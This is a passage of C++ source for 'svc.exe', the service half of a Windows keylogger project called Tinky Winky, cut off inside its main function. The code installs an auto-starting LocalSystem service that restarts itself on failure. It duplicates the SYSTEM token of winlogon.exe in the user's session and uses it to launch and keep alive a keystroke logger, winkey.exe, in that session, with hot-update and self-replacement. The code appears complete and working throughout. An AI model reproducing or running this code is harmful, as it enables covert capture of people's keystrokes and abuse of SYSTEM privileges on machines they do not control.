// Tinky Winky - svc.exe (C++)
//
// Contents:
//   report                    push a SERVICE_STATUS to the SCM
//   token                     DuplicateTokenEx wrapper, service-only
//   impersonation             scope guard around ImpersonateLoggedOnUser
//   enable_privilege          AdjustTokenPrivileges on the process token
//   system_token_for_session  winlogon.exe of a session -> primary token
//   sc_handle                 CloseServiceHandle guard
//   with_service              open the service, run a lambda, close once
//   supervisor::run           session loop: launch, keep alive, hot update
//   supervisor::launch        CreateProcessAsUser + session verification
//   service_main / control    SCM plumbing
//   payload_pid / state_name / start_name    richer `status` output
//   cmd_install/start/stop/delete/status/update + kCommands table//
// Registers the "tinky" service, impersonates a SYSTEM token taken from the
// interactive session's winlogon.exe and launches winkey.exe into that session.
// A service runs in session 0, which has no input desktop, so the payload has to
// be created in the session that actually owns the keyboard.
//
// Commands: install | start | stop | delete | status | update <new-svc.exe>
#include "config.hpp"
#include "tinky.hpp"

#include <sddl.h>
#include <tlhelp32.h>
#include <winsvc.h>

#include <atomic>
#include <cwchar>
#include <memory>
#include <string>
#include <vector>

namespace {

using namespace tinky;

SERVICE_STATUS_HANDLE       g_status_handle = nullptr;
SERVICE_STATUS              g_status{};
std::atomic<struct supervisor*> g_current{nullptr};

// Timings, named once instead of repeated as bare milliseconds.
constexpr DWORD kStopTimeout   = 10000;
constexpr DWORD kSessionPoll   = 3000;
constexpr DWORD kSuperviseTick = 2000;
constexpr DWORD kExitWait      = 1500;

void report(DWORD state, DWORD wait_hint) {
    g_status.dwServiceType      = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwCurrentState     = state;
    g_status.dwWaitHint         = wait_hint;
    g_status.dwCheckPoint       = (state == SERVICE_RUNNING || state == SERVICE_STOPPED) ? 0u : 1u;
    g_status.dwControlsAccepted = (state == SERVICE_RUNNING)
                                      ? (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN)
                                      : 0u;
    if (g_status_handle != nullptr) {
        (void)::SetServiceStatus(g_status_handle, &g_status);
    }
}

// --------------------------------------------------------------- tokens ----
//
// Service-only: the keylogger and the tests never touch tokens, which is why
// this code lives here rather than in the shared foundation.

class token {
public:
    token() noexcept = default;
    explicit token(HANDLE raw) noexcept : handle_(raw) {}

    token(token&&) noexcept = default;
    token& operator=(token&&) noexcept = default;
    token(const token&) = delete;
    token& operator=(const token&) = delete;

    [[nodiscard]] HANDLE get() const noexcept { return handle_.get(); }
    [[nodiscard]] explicit operator bool() const noexcept { return static_cast<bool>(handle_); }

    [[nodiscard]] static token open(DWORD pid, DWORD access) {
        handle process(::OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid));
        check_handle(process.get(), "OpenProcess");
        HANDLE raw = nullptr;
        check(::OpenProcessToken(process.get(), access, &raw), "OpenProcessToken");
        return token(raw);
    }

    [[nodiscard]] token duplicate_primary(DWORD access = MAXIMUM_ALLOWED) const {
        HANDLE raw = nullptr;
        check(::DuplicateTokenEx(handle_.get(), access, nullptr, SecurityImpersonation,
                                 TokenPrimary, &raw),
              "DuplicateTokenEx");
        return token(raw);
    }

    [[nodiscard]] std::wstring sid_string() const {
        ULONG_PTR info[64];
        DWORD     needed = 0;
        check(::GetTokenInformation(handle_.get(), TokenUser, info,
                                    static_cast<DWORD>(sizeof(info)), &needed),
              "GetTokenInformation");
        const auto* user = reinterpret_cast<const TOKEN_USER*>(info);
        LPWSTR      text = nullptr;
        if (::ConvertSidToStringSidW(user->User.Sid, &text) == FALSE) {
            throw_last_error("ConvertSidToStringSidW");
        }
        std::wstring result(text);
        (void)::LocalFree(text);
        return result;
    }

private:
    handle handle_;
};

// Owns RevertToSelf: revert() both reverts and disarms, so the
// CreateProcessWithTokenW fallback cannot revert twice.
class impersonation {
public:
    explicit impersonation(const token& impersonated) {
        check(::ImpersonateLoggedOnUser(impersonated.get()), "ImpersonateLoggedOnUser");
        active_ = true;
    }
    ~impersonation() { revert(); }
    impersonation(impersonation&& other) noexcept : active_(std::exchange(other.active_, false)) {}
    impersonation& operator=(impersonation&& other) noexcept {
        if (this != &other) {
            revert();
            active_ = std::exchange(other.active_, false);
        }
        return *this;
    }
    impersonation(const impersonation&) = delete;
    impersonation& operator=(const impersonation&) = delete;

    void revert() noexcept {
        if (active_) {
            (void)::RevertToSelf();
            active_ = false;
        }
    }

private:
    bool active_ = false;
};

bool enable_privilege(const wchar_t* name) noexcept {
    handle process_token;
    if (::OpenProcessToken(::GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                           process_token.put()) == FALSE) {
        return false;
    }
    TOKEN_PRIVILEGES privileges{};
    privileges.PrivilegeCount = 1;
    if (::LookupPrivilegeValueW(nullptr, name, &privileges.Privileges[0].Luid) == FALSE) {
        return false;
    }
    privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    ::SetLastError(ERROR_SUCCESS);
    if (::AdjustTokenPrivileges(process_token.get(), FALSE, &privileges,
                                static_cast<DWORD>(sizeof(privileges)), nullptr,
                                nullptr) == FALSE) {
        return false;
    }
    return ::GetLastError() != ERROR_NOT_ALL_ASSIGNED;
}

// Duplicates winlogon.exe's primary token in the given session. Returns nullopt
// when nobody is logged on or access is denied: that is an expected state.
std::optional<token> system_token_for_session(DWORD session_id) {
    handle snapshot(::CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
    if (!snapshot) {
        return std::nullopt;
    }

    PROCESSENTRY32W entry{};
    entry.dwSize = static_cast<DWORD>(sizeof(entry));
    if (::Process32FirstW(snapshot.get(), &entry) == FALSE) {
        return std::nullopt;
    }

    do {
        DWORD owner = 0;
        if (::_wcsicmp(entry.szExeFile, L"winlogon.exe") != 0) {
            continue;
        }
        if (::ProcessIdToSessionId(entry.th32ProcessID, &owner) == FALSE || owner != session_id) {
            continue;
        }
        try {
            const token source = token::open(entry.th32ProcessID,
                                             TOKEN_DUPLICATE | TOKEN_QUERY |
                                                 TOKEN_ASSIGN_PRIMARY | TOKEN_ADJUST_DEFAULT |
                                                 TOKEN_ADJUST_SESSIONID);
            return source.duplicate_primary();
        } catch (const win32_error&) {
            return std::nullopt;
        }
    } while (::Process32NextW(snapshot.get(), &entry) != FALSE);

    return std::nullopt;
}

// SC_HANDLE is released with CloseServiceHandle, not CloseHandle.
class sc_handle {
public:
    explicit sc_handle(SC_HANDLE value) noexcept : value_(value) {}
    ~sc_handle() {
        if (value_ != nullptr) {
            (void)::CloseServiceHandle(value_);
        }
    }
    sc_handle(sc_handle&& other) noexcept : value_(std::exchange(other.value_, nullptr)) {}
    sc_handle& operator=(sc_handle&& other) noexcept {
        if (this != &other) {
            if (value_ != nullptr) {
                (void)::CloseServiceHandle(value_);
            }
            value_ = std::exchange(other.value_, nullptr);
        }
        return *this;
    }
    sc_handle(const sc_handle&) = delete;
    sc_handle& operator=(const sc_handle&) = delete;
    [[nodiscard]] SC_HANDLE get() const noexcept { return value_; }
    [[nodiscard]] explicit operator bool() const noexcept { return value_ != nullptr; }

private:
    SC_HANDLE value_;
};

struct supervisor {
    supervisor(config cfg, std::wstring dir, std::wstring ini, std::wstring payload, trace& log)
        : cfg_(std::move(cfg)), dir_(std::move(dir)), ini_(std::move(ini)),
          payload_(std::move(payload)), log_(log),
          stop_(::CreateEventW(nullptr, TRUE, FALSE, nullptr)),
          signal_(::CreateEventW(nullptr, TRUE, FALSE, kStopEvent)),
          job_(::CreateJobObjectW(nullptr, nullptr)) {
        check_handle(stop_.get(), "CreateEvent");
        check_handle(signal_.get(), "CreateEvent(stop)");
        check_handle(job_.get(), "CreateJobObject");

        // The job owns the payload lifetime: closing it, including when the
        // service is killed, takes the keylogger with it.
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION limits{};
        limits.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        check(::SetInformationJobObject(job_.get(), JobObjectExtendedLimitInformation, &limits,
                                        static_cast<DWORD>(sizeof(limits))),
              "SetInformationJobObject");
    }

    supervisor(const supervisor&) = delete;
    supervisor& operator=(const supervisor&) = delete;
    supervisor(supervisor&&) = delete;
    supervisor& operator=(supervisor&&) = delete;

    void request_stop() noexcept {
        (void)::SetEvent(stop_.get());
        (void)::SetEvent(signal_.get());
    }

    void run() {
        while (::WaitForSingleObject(stop_.get(), 0) != WAIT_OBJECT_0) {
            const DWORD session = ::WTSGetActiveConsoleSessionId();
            if (session == 0 || session == 0xFFFFFFFFu) {
                log_.write(L"no interactive session, waiting");
                (void)::WaitForSingleObject(stop_.get(), kSessionPoll);
                continue;
            }

            handle child;
            bool   started = false;
            try {
                started = launch(session, child);
            } catch (const std::exception& error) {
                log_.write(std::wstring(L"launch failed: ") + text::from_utf8(error.what()));
            }
            if (!started) {
                (void)::WaitForSingleObject(stop_.get(), cfg_.restart_delay_ms);
                continue;
            }

            const auto stamp = paths::last_write_time(payload_);
            for (;;) {
                HANDLE      waits[2] = { stop_.get(), child.get() };
                const DWORD ready = ::WaitForMultipleObjects(2, waits, FALSE, kSuperviseTick);

                if (ready == WAIT_OBJECT_0) {                 // SCM asked us to stop
                    log_.write(L"stop requested, terminating the payload");
                    (void)::SetEvent(signal_.get());
                    (void)::WaitForSingleObject(child.get(), kExitWait);
                    stop_child(child);
                    return;
                }
                if (ready == WAIT_OBJECT_0 + 1) {             // payload died
                    log_.write(std::format(L"payload exited, respawning in {} ms",
                                           cfg_.restart_delay_ms));
                    child.reset();
                    (void)::WaitForSingleObject(stop_.get(), cfg_.restart_delay_ms);
                    break;
                }
                if (ready != WAIT_TIMEOUT) {
                    stop_child(child);
                    break;
                }
                if (::WTSGetActiveConsoleSessionId() != session) {
                    log_.write(L"console session changed, restarting the payload");
                    (void)::SetEvent(signal_.get());
                    (void)::WaitForSingleObject(child.get(), kExitWait);
                    stop_child(child);
                    break;
                }
                if (cfg_.hot_update && stamp.has_value()) {
                    const auto now = paths::last_write_time(payload_);
                    if (now.has_value() && *now != *stamp) {
                        log_.write(L"payload updated on disk, hot restarting");
                        (void)::SetEvent(signal_.get());
                        (void)::WaitForSingleObject(child.get(), kExitWait);
                        stop_child(child);
                        break;
                    }
                }
            }
        }
    }

private:
    bool launch(DWORD session, handle& child) {
        const auto token = system_token_for_session(session);
        if (!token.has_value()) {
            log_.write(std::format(L"no SYSTEM token for session {}", session));
            return false;
        }

        std::wstring       command = std::format(L"\"{}\" --config \"{}\"", payload_, ini_);
        STARTUPINFOW       startup{};
        startup.cb        = static_cast<DWORD>(sizeof(startup));
        startup.lpDesktop = const_cast<LPWSTR>(kDesktop);

        PROCESS_INFORMATION info{};
        const DWORD flags = CREATE_UNICODE_ENVIRONMENT | CREATE_SUSPENDED | CREATE_NO_WINDOW;
        bool        created = false;

        {
            // The guard reverts on every exit from this scope.
            impersonation impersonate(*token);
            created = ::CreateProcessAsUserW(token->get(), nullptr, command.data(), nullptr,
                                             nullptr, FALSE, flags, nullptr, dir_.c_str(),
                                             &startup, &info) != FALSE;
            if (!created) {
                const DWORD error = ::GetLastError();
                if (error == ERROR_PRIVILEGE_NOT_HELD || error == ERROR_ACCESS_DENIED) {
                    // CreateProcessWithTokenW checks SeImpersonatePrivilege on the
                    // caller's token, so the impersonation must be dropped first.
                    impersonate.revert();
                    created = ::CreateProcessWithTokenW(token->get(), LOGON_WITH_PROFILE, nullptr,
                                                        command.data(), flags, nullptr,
                                                        dir_.c_str(), &startup, &info) != FALSE;
                }
            }
        }
        if (!created) {
            log_.write(std::format(L"cannot launch the payload ({})", ::GetLastError()));
            return false;
        }

        child.reset(info.hProcess);

        // CreateProcessWithTokenW ignores the token's session and always uses the
        // caller's. A payload in session 0 would be a deaf keylogger, so check
        // where it landed instead of supervising it happily.
        DWORD child_session = 0xFFFFFFFFu;
        if (::ProcessIdToSessionId(info.dwProcessId, &child_session) == FALSE ||
            child_session != session) {
            log_.write(std::format(L"payload landed in session {}, expected {}",
                                   child_session, session));
            (void)::TerminateProcess(child.get(), 1);
            child.reset();
            (void)::CloseHandle(info.hThread);
            return false;
        }

        if (::AssignProcessToJobObject(job_.get(), child.get()) == FALSE) {
            log_.write(std::format(L"AssignProcessToJobObject failed ({})", ::GetLastError()));
        }
        // The child was created suspended so it can be placed in the job first.
        (void)::ResumeThread(info.hThread);
        (void)::CloseHandle(info.hThread);
        return true;
    }

    void stop_child(handle& child) noexcept {
        (void)::TerminateJobObject(job_.get(), 1);
        child.reset();
    }

    config       cfg_;
    std::wstring dir_, ini_, payload_;
    trace&       log_;
    handle       stop_, signal_, job_;
};

DWORD WINAPI control_handler(DWORD code, DWORD, LPVOID, LPVOID) {
    if (code == SERVICE_CONTROL_STOP || code == SERVICE_CONTROL_SHUTDOWN) {
        if (g_status.dwCurrentState == SERVICE_RUNNING) {
            report(SERVICE_STOP_PENDING, 15000);
            if (supervisor* runtime = g_current.load()) {
                runtime->request_stop();
            }
        }
        return NO_ERROR;
    }
    return code == SERVICE_CONTROL_INTERROGATE ? NO_ERROR : ERROR_CALL_NOT_IMPLEMENTED;
}

void WINAPI service_main(DWORD, wchar_t**) {
    g_status_handle = ::RegisterServiceCtrlHandlerExW(kService, control_handler, nullptr);
    if (g_status_handle == nullptr) {
        return;
    }
    report(SERVICE_START_PENDING, 10000);

    try {
        const std::wstring base = paths::module_directory();
        const std::wstring ini = paths::join(base, kConfigName);
        trace              log(paths::join(base, kServiceLog));

        supervisor runtime(config::load(ini), base, ini, paths::join(base, kPayload), log);
        g_current.store(&runtime);

        (void)enable_privilege(SE_ASSIGNPRIMARYTOKEN_NAME);
        (void)enable_privilege(SE_INCREASE_QUOTA_NAME);
        (void)enable_privilege(SE_IMPERSONATE_NAME);

        report(SERVICE_RUNNING, 0);
        log.write(L"service running");
        runtime.run();
        log.write(L"service stopped");
    } catch (const std::exception&) {
        report(SERVICE_STOPPED, ERROR_SERVICE_SPECIFIC_ERROR);
        return;
    }
    g_current.store(nullptr);
    report(SERVICE_STOPPED, 0);
}

int run_service() {
    SERVICE_TABLE_ENTRYW table[2]{};
    table[0].lpServiceName = const_cast<LPWSTR>(kService);
    table[0].lpServiceProc = service_main;

    if (::StartServiceCtrlDispatcherW(table) != FALSE) {
        return 0;
    }
    if (::GetLastError() == ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
        console::err(L"svc.exe must be started by the Service Control Manager.");
        console::err(L"Use: svc.exe install | start | stop | delete | status");
    } else {
        console::err(std::format(L"StartServiceCtrlDispatcher failed ({}).", ::GetLastError()));
    }
    return 1;
}

// --------------------------------------------------------------- commands --

sc_handle open_manager(DWORD access) {
    sc_handle manager(::OpenSCManagerW(nullptr, nullptr, access));
    if (!manager) {
        console::err(std::format(L"OpenSCManager failed ({}). Run this from an elevated prompt.",
                                 ::GetLastError()));
    }
    return manager;
}

// Runs one operation against an existing service handle. Every command that
// needs an installed service goes through here, so the open/close/error
// plumbing exists once instead of five times.
template <class Action>
int with_service(DWORD access, Action action) {
    sc_handle manager(::OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT));
    if (!manager) {
        console::err(std::format(L"OpenSCManager failed ({}).", ::GetLastError()));
        return 1;
    }
    sc_handle service(::OpenServiceW(manager.get(), kService, access));
    if (!service) {
        console::err(std::format(L"OpenService failed ({}). Is the service installed?",
                                 ::GetLastError()));
        return 1;
    }
    return action(service.get());
}

bool wait_state(SC_HANDLE service, DWORD wanted, DWORD timeout_ms) {
    for (DWORD waited = 0; waited <= timeout_ms; waited += 200) {
        SERVICE_STATUS status{};
        if (::QueryServiceStatus(service, &status) == FALSE) {
            return false;
        }
        if (status.dwCurrentState == wanted) {
            return true;
        }
        ::Sleep(200);
    }
    return false;
}

// PID of a winkey.exe whose image is our payload, 0 when none is running.
DWORD payload_pid() {
    const std::wstring payload = paths::join(paths::module_directory(), kPayload);
    handle             snapshot(::CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
    if (!snapshot) {
        return 0;
    }
    PROCESSENTRY32W entry{};
    entry.dwSize = static_cast<DWORD>(sizeof(entry));
    if (::Process32FirstW(snapshot.get(), &entry) == FALSE) {
        return 0;
    }
    do {
        if (::_wcsicmp(entry.szExeFile, kPayload) != 0) {
            continue;
        }
        handle process(::OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                                     entry.th32ProcessID));
        if (!process) {
            continue;
        }
        std::wstring image(MAX_PATH * 2, L'\0');
        DWORD        size = static_cast<DWORD>(image.size());
        if (::QueryFullProcessImageNameW(process.get(), 0u, image.data(), &size) != FALSE) {
            image.resize(size);
            if (::_wcsicmp(image.c_str(), payload.c_str()) == 0) {
                return entry.th32ProcessID;
            }
        }
    } while (::Process32NextW(snapshot.get(), &entry) != FALSE);
    return 0;
}

const wchar_t* state_name(DWORD state) {
    static const wchar_t* names[] = { L"UNKNOWN", L"STOPPED", L"START_PENDING",
                                      L"STOP_PENDING", L"RUNNING", L"CONTINUE_PENDING",
                                      L"PAUSE_PENDING", L"PAUSED" };
    return state < ARRAYSIZE(names) ? names[state] : L"UNKNOWN";
}

const wchar_t* start_name(DWORD start) {
    switch (start) {
    case SERVICE_BOOT_START:   return L"BOOT";
    case SERVICE_SYSTEM_START: return L"SYSTEM";
    case SERVICE_AUTO_START:   return L"AUTO";
    case SERVICE_DEMAND_START: return L"DEMAND";
    case SERVICE_DISABLED:     return L"DISABLED";
    default:                   return L"UNKNOWN";
    }
}

int cmd_install(std::wstring_view) {
    const sc_handle manager = open_manager(SC_MANAGER_CREATE_SERVICE);
    if (!manager) {
        return 1;
    }

    const std::wstring image = std::format(L"\"{}\"", paths::module_path());
    const sc_handle    service(::CreateServiceW(manager.get(), kService, kService,
                                                SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                                                SERVICE_AUTO_START, SERVICE_ERROR_NORMAL,
                                                image.c_str(), nullptr, nullptr, nullptr,
                                                L"LocalSystem", nullptr));
    if (!service) {
        const DWORD error = ::GetLastError();
        console::err(error == ERROR_SERVICE_EXISTS
                         ? L"Service (tinky) is already installed."
                         : std::format(L"CreateService failed ({}).", error));
        return 1;
    }

    SC_ACTION actions[3]{};
    actions[0].Type  = SC_ACTION_RESTART;
    actions[0].Delay = 5000;
    actions[1].Type  = SC_ACTION_RESTART;
    actions[1].Delay = 10000;
    actions[2].Type  = SC_ACTION_NONE;
    SERVICE_FAILURE_ACTIONSW failure{};
    failure.dwResetPeriod = 3600;
    failure.cActions      = 3;
    failure.lpsaActions   = actions;
    (void)::ChangeServiceConfig2W(service.get(), SERVICE_CONFIG_FAILURE_ACTIONS, &failure);

    SERVICE_DESCRIPTIONW description{};
    description.lpDescription =
        const_cast<LPWSTR>(L"Tinky Winky - launches the keystroke logger in the interactive session.");
    (void)::ChangeServiceConfig2W(service.get(), SERVICE_CONFIG_DESCRIPTION, &description);

    console::out(L"Service (tinky) installed successfully.");
    return 0;
}

int cmd_start(std::wstring_view) {
    return with_service(SERVICE_START | SERVICE_QUERY_STATUS, [](SC_HANDLE service) {
        if (::StartServiceW(service, 0, nullptr) != FALSE) {
            console::out(L"Service (tinky) started successfully.");
            return 0;
        }
        if (::GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
            console::out(L"Service (tinky) is already running.");
            return 0;
        }
        console::err(std::format(L"StartService failed ({}).", ::GetLastError()));
        return 1;
    });
}

int cmd_stop(std::wstring_view) {
    return with_service(SERVICE_STOP | SERVICE_QUERY_STATUS, [](SC_HANDLE service) {
        SERVICE_STATUS status{};
        if (::QueryServiceStatus(service, &status) == FALSE) {
            console::err(std::format(L"QueryServiceStatus failed ({}).", ::GetLastError()));
            return 1;
        }
        if (status.dwCurrentState == SERVICE_STOPPED) {
            console::out(L"Service (tinky) is already stopped.");
            return 0;
        }
        SERVICE_STATUS ignored{};
        if (::ControlService(service, SERVICE_CONTROL_STOP, &ignored) == FALSE) {
            console::err(std::format(L"ControlService failed ({}).", ::GetLastError()));
            return 1;
        }
        if (!wait_state(service, SERVICE_STOPPED, kStopTimeout)) {
            console::err(L"Service (tinky) did not stop in time.");
            return 1;
        }
        console::out(L"Service (tinky) stopped successfully.");
        return 0;
    });
}

int cmd_delete(std::wstring_view) {
    return with_service(SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE, [](SC_HANDLE service) {
        SERVICE_STATUS status{};
        if (::QueryServiceStatus(service, &status) != FALSE &&
            status.dwCurrentState != SERVICE_STOPPED) {
            SERVICE_STATUS ignored{};
            if (::ControlService(service, SERVICE_CONTROL_STOP, &ignored) != FALSE) {
                (void)wait_state(service, SERVICE_STOPPED, kStopTimeout);
            }
        }
        if (::DeleteService(service) == FALSE) {
            console::err(std::format(L"DeleteService failed ({}).", ::GetLastError()));
            return 1;
        }
        console::out(L"Service (tinky) deleted successfully.");
        return 0;
    });
}

int cmd_status(std::wstring_view) {
    return with_service(SERVICE_QUERY_STATUS | SERVICE_QUERY_CONFIG, [](SC_HANDLE service) {
        SERVICE_STATUS_PROCESS status{};
        DWORD                  needed = 0;
        if (::QueryServiceStatusEx(service, SC_STATUS_PROCESS_INFO,
                                   reinterpret_cast<LPBYTE>(&status),
                                   static_cast<DWORD>(sizeof(status)), &needed) == FALSE) {
            console::err(std::format(L"QueryServiceStatusEx failed ({}).", ::GetLastError()));
            return 1;
        }
        console::out(std::format(L"Service (tinky) state: {}",
                                 state_name(status.dwCurrentState)));
        console::out(std::format(L"  service pid: {}", status.dwProcessId));
        console::out(std::format(L"  wait hint: {} ms, checkpoint: {}", status.dwWaitHint,
                                 status.dwCheckPoint));

        (void)::QueryServiceConfigW(service, nullptr, 0, &needed);
        if (needed > 0) {
            std::vector<BYTE> buffer(needed);
            auto*             config = reinterpret_cast<QUERY_SERVICE_CONFIGW*>(buffer.data());
            if (::QueryServiceConfigW(service, config, needed, &needed) != FALSE) {
                console::out(std::format(L"  start type: {}", start_name(config->dwStartType)));
                console::out(std::format(L"  image path: {}",
                                         config->lpBinaryPathName != nullptr
                                             ? config->lpBinaryPathName
                                             : L""));
            }
        }

        const DWORD payload = payload_pid();
        if (payload != 0) {
            console::out(std::format(L"  payload: {} pid {}", kPayload, payload));
        } else {
            console::out(L"  payload: not running");
        }
        return 0;
    });
}

// ----------------------------------------------------------- self-update --

std::wstring absolute_path(std::wstring_view path) {
    const std::wstring input(path);
    std::wstring       full(MAX_PATH, L'\0');
    for (;;) {
        const DWORD n = ::GetFullPathNameW(input.c_str(), static_cast<DWORD>(full.size()),
                                           full.data(), nullptr);
        if (n == 0) {
            return {};
        }
        if (static_cast<std::size_t>(n) < full.size()) {
            full.resize(n);
            return full;
        }
        full.resize(n);
    }
}

bool is_pe_image(const std::wstring& path) {
    handle file(::CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (!file) {
        return false;
    }
    IMAGE_DOS_HEADER dos{};
    DWORD            read = 0;
    if (::ReadFile(file.get(), &dos, static_cast<DWORD>(sizeof(dos)), &read, nullptr) == FALSE ||
        read != static_cast<DWORD>(sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE ||
        dos.e_lfanew <= 0) {
        return false;
    }
    LARGE_INTEGER offset{};
    offset.QuadPart = dos.e_lfanew;
    if (::SetFilePointerEx(file.get(), offset, nullptr, FILE_BEGIN) == FALSE) {
        return false;
    }
    DWORD signature = 0;
    if (::ReadFile(file.get(), &signature, static_cast<DWORD>(sizeof(signature)), &read,
                   nullptr) == FALSE) {
        return false;
    }
    return read == static_cast<DWORD>(sizeof(signature)) && signature == IMAGE_NT_SIGNATURE;
}

// The console updater that spawned us can still hold the image for a moment.
bool move_with_retry(const std::wstring& from, const std::wstring& to) {
    DWORD error = ERROR_SUCCESS;
    for (int attempt = 0; attempt < 300; ++attempt) {
        if (::MoveFileExW(from.c_str(), to.c_str(),
                          MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH) != FALSE) {
            return true;
        }
        error = ::GetLastError();
        if (error != ERROR_SHARING_VIOLATION && error != ERROR_ACCESS_DENIED) {
            break;
        }
        ::Sleep(100);
    }
    ::SetLastError(error);
    return false;
}

// Runs from the temporary copy after the console svc.exe has exited.
int apply_update(const std::wstring& image, const std::wstring& source,
                 const std::wstring& dir, DWORD parent_pid) {
    (void)parent_pid;
    trace log(paths::join(dir, kServiceLog));

    sc_handle manager(::OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT));
    if (!manager) {
        log.write(std::format(L"update: OpenSCManager failed ({})", ::GetLastError()));
        return 1;
    }
    sc_handle service(::OpenServiceW(manager.get(), kService,
                                     SERVICE_STOP | SERVICE_START | SERVICE_QUERY_STATUS));
    if (!service) {
        log.write(std::format(L"update: OpenService failed ({})", ::GetLastError()));
        return 1;
    }

    SERVICE_STATUS status{};
    const bool was_running = ::QueryServiceStatus(service.get(), &status) != FALSE &&
                             status.dwCurrentState != SERVICE_STOPPED;
    if (was_running &&
        (::ControlService(service.get(), SERVICE_CONTROL_STOP, &status) == FALSE ||
         !wait_state(service.get(), SERVICE_STOPPED, kStopTimeout))) {
        log.write(L"update: service did not stop");
        return 1;
    }

    const std::wstring backup = image + L".old";
    (void)::DeleteFileW(backup.c_str());
    if (!move_with_retry(image, backup)) {
        log.write(std::format(L"update: cannot back up the image ({})", ::GetLastError()));
        if (was_running) {
            (void)::StartServiceW(service.get(), 0, nullptr);
        }
        return 1;
    }
    if (::CopyFileW(source.c_str(), image.c_str(), FALSE) == FALSE) {
        log.write(std::format(L"update: cannot install the image ({})", ::GetLastError()));
        (void)move_with_retry(backup, image);
        if (was_running) {
            (void)::StartServiceW(service.get(), 0, nullptr);
        }
        return 1;
    }

    if (was_running &&
        (::StartServiceW(service.get(), 0, nullptr) == FALSE ||
         !wait_state(service.get(), SERVICE_RUNNING, kStopTimeout))) {
        SERVICE_STATUS ignored{};
        log.write(std::format(L"update: new image did not start ({})", ::GetLastError()));
        (void)::ControlService(service.get(), SERVICE_CONTROL_STOP, &ignored);
        (void)wait_state(service.get(), SERVICE_STOPPED, 5000);
        (void)::DeleteFileW(image.c_str());
        (void)move_with_retry(backup, image);
        (void)::StartServiceW(service.get(), 0, nullptr);
        return 1;
    }

    (void)::DeleteFileW(backup.c_str());
    log.write(std::format(L"update: installed {}", source));
    const std::wstring self = paths::module_path();
    if (!self.empty()) {
        (void)::MoveFileExW(self.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
    return 0;
}

int cmd_update(std::wstring_view source) {
    if (source.empty()) {
        console::out(L"usage: svc.exe update <new-svc.exe>");
        return 1;
    }
    const std::wstring image = paths::module_path();
    const std::wstring dir   = paths::module_directory();
    const std::wstring full  = absolute_path(source);
    if (image.empty() || dir.empty() || full.empty()) {
        console::err(L"Cannot resolve the image paths.");
        return 1;
    }
    if (::_wcsicmp(full.c_str(), image.c_str()) == 0) {
        console::out(L"The source is the running svc.exe.");
        return 1;
    }
    if (!is_pe_image(full)) {
        console::err(std::format(L"{} is not a valid executable.", full));
        return 1;
    }

    sc_handle manager(::OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT));
    if (!manager) {
        console::err(std::format(L"OpenSCManager failed ({}).", ::GetLastError()));
        return 1;
    }
    sc_handle service(::OpenServiceW(manager.get(), kService, SERVICE_QUERY_STATUS));
    if (!service) {
        console::err(std::format(L"Service (tinky) is not installed ({}).",
                                 ::GetLastError()));
        return 1;
    }

    std::wstring temp(MAX_PATH, L'\0');
    for (;;) {
        const DWORD n = ::GetTempPathW(static_cast<DWORD>(temp.size()), temp.data());
        if (n == 0) {
            console::err(std::format(L"GetTempPath failed ({}).", ::GetLastError()));
            return 1;
        }
        if (static_cast<std::size_t>(n) < temp.size()) {
            temp.resize(n);
            break;
        }
        temp.resize(n);
    }

    const std::wstring helper =
        temp + std::format(L"tinky-update-{}.exe", ::GetCurrentProcessId());
    if (::CopyFileW(image.c_str(), helper.c_str(), FALSE) == FALSE) {
        console::err(std::format(L"Cannot stage the updater ({}).", ::GetLastError()));
        return 1;
    }
    std::wstring command =
        std::format(L"\"{}\" --apply-update \"{}\" \"{}\" \"{}\" {}", helper, image, full,
                    dir, ::GetCurrentProcessId());

    STARTUPINFOW        startup{};
    PROCESS_INFORMATION child{};
    startup.cb = static_cast<DWORD>(sizeof(startup));
    if (::CreateProcessW(helper.c_str(), command.data(), nullptr, nullptr, FALSE,
                         CREATE_NO_WINDOW, nullptr, nullptr, &startup, &child) == FALSE) {
        (void)::DeleteFileW(helper.c_str());
        console::err(std::format(L"Cannot start the updater ({}).", ::GetLastError()));
        return 1;
    }
    (void)::CloseHandle(child.hThread);
    (void)::CloseHandle(child.hProcess);

    console::out(L"Update scheduled; the service will be replaced and restarted.");
    return 0;
}

// The command table is the single source of truth: dispatch and the usage text
// are both generated from it, so a new command cannot go undocumented.
struct command {
    std::wstring_view name;
    std::wstring_view arg;
    int (*run)(std::wstring_view);
};

constexpr command kCommands[] = {
    { L"install", L"",               cmd_install },
    { L"start",   L"",               cmd_start   },
    { L"stop",    L"",               cmd_stop    },
    { L"delete",  L"",               cmd_delete  },
    { L"status",  L"",               cmd_status  },
    { L"update",  L" <new-svc.exe>", cmd_update  }
};

void usage() {
    console::out(L"usage: svc.exe <command>");
    for (const command& item : kCommands) {
        console::out(std::format(L"  {}{}", item.name, item.arg));
    }
}

}  // namespace

int wmain(int argc, wchar_t** argv) {
    using namespace tinky;

    const std::vector<std::wstring> args(argv + 1, argv + argc);
    if (args.empty()) {
        return run_service();
    }
    if (args.size() >= 5 && args[0] == L"--apply-update") {
        return apply_update(args[1], args[2], args[3],
                            static_cast<DWORD>(std::wcstoul(args[4].c_str(), nullptr, 10)));
    }
    for (const command& item : kCommands) {
